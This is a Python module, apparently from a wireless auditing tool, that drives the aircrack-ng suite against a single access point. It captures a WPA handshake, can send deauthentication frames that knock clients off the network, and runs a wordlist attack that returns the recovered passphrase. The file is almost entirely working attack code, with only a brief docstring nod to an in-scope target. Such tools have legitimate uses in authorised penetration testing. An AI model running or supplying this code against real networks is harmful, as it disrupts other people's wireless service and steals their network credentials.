"""Capture a WPA handshake for one AP and run aircrack-ng against a wordlist.

This is the I/O edge: it shells out to the aircrack-ng suite. Injection (deauth)
needs an injection-capable adapter in monitor mode and an in-scope target.
"""
from __future__ import annotations

import logging
import re
import subprocess
import sys
import time
from pathlib import Path

from .scan import AP

__all__ = ["capture_and_crack", "audit_target", "AircrackMissing"]

logger = logging.getLogger(__name__)

_DEAUTH_SETTLE_SECONDS = 5  # let airodump lock onto the AP before deauthing
_KEY_FOUND = re.compile(r"KEY FOUND!\s*\[\s*(.*?)\s*\]")


class AircrackMissing(RuntimeError):
    """Raised when the aircrack-ng suite is not installed."""


def _deauth(bssid: str, iface: str, count: int) -> None:
    """Send `count` deauth frames to force a client to reconnect."""
    logger.info("Sending %d deauth frame(s) to %s", count, bssid)
    subprocess.run(["aireplay-ng", "--deauth", str(count), "-a", bssid, iface],
                   check=False)


def _capture_handshake(ap: AP, iface: str, seconds: int, deauth: int) -> Path:
    """Capture ~`seconds` of traffic for one AP, optionally deauthing to force a
    handshake. Returns the .cap path. Raises AircrackMissing if airodump-ng is
    not installed."""
    cap_prefix = f"handshake_{ap.bssid.replace(':', '')}"
    logger.info("Capturing %s (%s) ch%s for ~%ds",
                ap.essid, ap.bssid, ap.channel, seconds)
    try:
        dump = subprocess.Popen(
            ["airodump-ng", "-c", ap.channel, "--bssid", ap.bssid,
             "-w", cap_prefix, "--output-format", "pcap", iface],
        )
    except FileNotFoundError as exc:
        raise AircrackMissing("airodump-ng not found; install aircrack-ng") from exc

    try:
        if deauth > 0:
            time.sleep(_DEAUTH_SETTLE_SECONDS)
            _deauth(ap.bssid, iface, deauth)
        dump.wait(timeout=seconds)
    except subprocess.TimeoutExpired:
        dump.terminate()
    return Path(f"{cap_prefix}-01.cap")


def _crack(cap: Path, bssid: str, wordlist: str) -> str | None:
    """Run aircrack-ng over `wordlist` against the capture. Returns the recovered
    key, or None if it is not in the list. Raises AircrackMissing if aircrack-ng
    is not installed."""
    logger.info("Running aircrack-ng on %s", cap)
    try:
        proc = subprocess.run(
            ["aircrack-ng", "-w", wordlist, "-b", bssid, str(cap)],
            check=False, text=True, capture_output=True)
    except FileNotFoundError as exc:
        raise AircrackMissing("aircrack-ng not found; install aircrack-ng") from exc
    sys.stdout.write(proc.stdout)  # keep aircrack-ng's own report visible
    if proc.stderr:
        sys.stderr.write(proc.stderr)
    match = _KEY_FOUND.search(proc.stdout)
    return match.group(1) if match else None


def audit_target(ap: AP, iface: str, wordlist: str, seconds: int,
                 deauth: int = 0) -> str | None:
    """Capture a handshake for one AP and try to crack it with `wordlist`.

    Returns the recovered passphrase, or None if the handshake was not cracked.
    Raises AircrackMissing if the aircrack-ng suite is not installed."""
    cap = _capture_handshake(ap, iface, seconds, deauth)
    return _crack(cap, ap.bssid, wordlist)


def capture_and_crack(ap: AP, iface: str, wordlist: str, seconds: int,
                      deauth: int = 0) -> Path:
    """Capture and crack one AP, returning the capture file path. Thin wrapper
    around audit_target kept for callers that want the .cap path."""
    cap = _capture_handshake(ap, iface, seconds, deauth)
    _crack(cap, ap.bssid, wordlist)
    return cap
